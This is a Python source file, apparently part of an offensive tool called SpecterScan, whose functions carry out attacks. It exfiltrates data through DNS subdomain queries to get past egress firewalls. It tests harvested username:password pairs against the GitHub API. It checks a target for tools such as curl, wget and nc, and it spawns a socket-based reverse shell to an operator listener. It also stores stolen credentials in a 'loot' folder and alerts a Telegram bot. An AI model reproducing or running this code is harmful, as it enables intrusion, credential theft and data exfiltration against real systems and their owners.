"""
SPECTERSCAN — Advanced Red Team Operations & Evasion Module (`core/operations.py`)
Author / Maintainer: Senior Operator / DaddyG
"""
import os
import json
import socket
import struct
import subprocess
import base64
import requests
from datetime import datetime, timezone

class RedTeamOperations:
    
    @staticmethod
    def dns_tunnel_exfil(data: str, domain: str) -> bool:
        """
        Encodes carved secrets or loot into subdomain labels and fires DNS queries 
        to bypass strict HTTP/HTTPS egress firewalls.
        """
        if not data or not domain:
            return False
        try:
            # Base64 encode and strip padding characters for DNS label compatibility
            encoded = base64.b32encode(data.encode('utf-8')).decode('utf-8').rstrip('=').lower()
            
            # Split into standard 63-character DNS label chunks
            chunk_size = 50
            chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]
            
            for index, chunk in enumerate(chunks):
                query = f"s{index}.{chunk}.{domain}"
                try:
                    socket.gethostbyname(query)
                except socket.gaierror:
                    pass # Expected if authoritative nameserver isn't actively listening, query still transmits out
            return True
        except Exception:
            return False

    @staticmethod
    def validate_enterprise_credentials(credentials_list):
        """
        Batch validates harvested username:password pairs or API keys against common 
        endpoints while honoring jitter and non-destructive checks.
        """
        validated_hits = []
        for cred in credentials_list:
            # Format expected: username:password or token string
            if ":" in cred:
                user, pwd = cred.split(":", 1)
                # Check against standard github / gitlab / service auth mock headers
                try:
                    headers = {"User-Agent": "SpecterScan-Recon/3.1"}
                    resp = requests.get("https://api.github.com/user", auth=(user.strip(), pwd.strip()), timeout=5)
                    if resp.status_code == 200:
                        validated_hits.append({"credential": cred, "status": "ACTIVE_AUTHENTICATED", "source": "GitHub API"})
                except Exception:
                    pass
        return validated_hits

    @staticmethod
    def native_lotl_enumerator() -> dict:
        """
        Living-off-the-Land (LotL) scanner: Checks for native administrative binaries 
        and script runtimes available on the target node for proxy execution.
        """
        binaries = ["curl", "wget", "nc", "python3", "perl", "gcc", "base64", "openssl"]
        available_tools = {}
        for binary in binaries:
            try:
                # Use native system path checking
                path = subprocess.run(["which", binary], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=3)
                if path.returncode == 0:
                    available_tools[binary] = path.stdout.strip()
            except Exception:
                continue
        return available_tools

    @staticmethod
    def spawn_pty_tunnel(listener_ip: str, listener_port: int) -> bool:
        """
        Spawns a resilient interactive PTY reverse shell back to the operator control node 
        when a foothold or local execution wrapper is established.
        """
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((listener_ip, int(listener_port)))
            # Duplicate standard input/output descriptors to the socket for live terminal control
            os.dup2(s.fileno(), 0)
            os.dup2(s.fileno(), 1)
            os.dup2(s.fileno(), 2)
            os.execl('/bin/sh', '/bin/sh', '-i')
        except Exception:
            return False

    @staticmethod
    def register_active_listener_beacon(scan_id: int, target: str, validated_credentials: list, tg_token: str = None, tg_chat: str = None):
        """
        Registers high-value findings into an active operator staging cache 
        and immediately broadcasts an active listener alert to the operator Telegram bot.
        """
        staging_payload = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "scan_id": scan_id,
            "target": target,
            "action_required": "ACTIVE_FOOTHOLD_REQUIRED",
            "verified_assets": validated_credentials
        }
        
        # Write staging artifact to a secure local operations cache
        staging_path = os.path.join("loot", f"active_listener_queue_{scan_id}.json")
        os.makedirs("loot", exist_ok=True)
        try:
            with open(staging_path, "w") as f:
                json.dump(staging_payload, f, indent=4)
        except Exception:
            pass

        # Broadcast active listener alert directly to Telegram listener console if provided
        if tg_token and tg_chat:
            try:
                alert_msg = (
                    f"🎯 *ACTIVE C2 LISTENER BEACON STAGED* 🎯\n\n"
                    f"- **Scan ID:** `{scan_id}`\n"
                    f"- **Target:** `{target}`\n"
                    f"- **Staged File:** `{staging_path}`\n"
                    f"- **Total Assets Queued:** `{len(validated_credentials)}`\n\n"
                    f"_Framework primed for interactive PTY shell or reverse proxy deployment._"
                )
                url = f"https://api.telegram.org/bot{tg_token}/sendMessage"
                payload = {
                    "chat_id": tg_chat,
                    "text": alert_msg,
                    "parse_mode": "Markdown"
                }
                requests.post(url, json=payload, timeout=10)
            except Exception:
                pass

        return staging_path
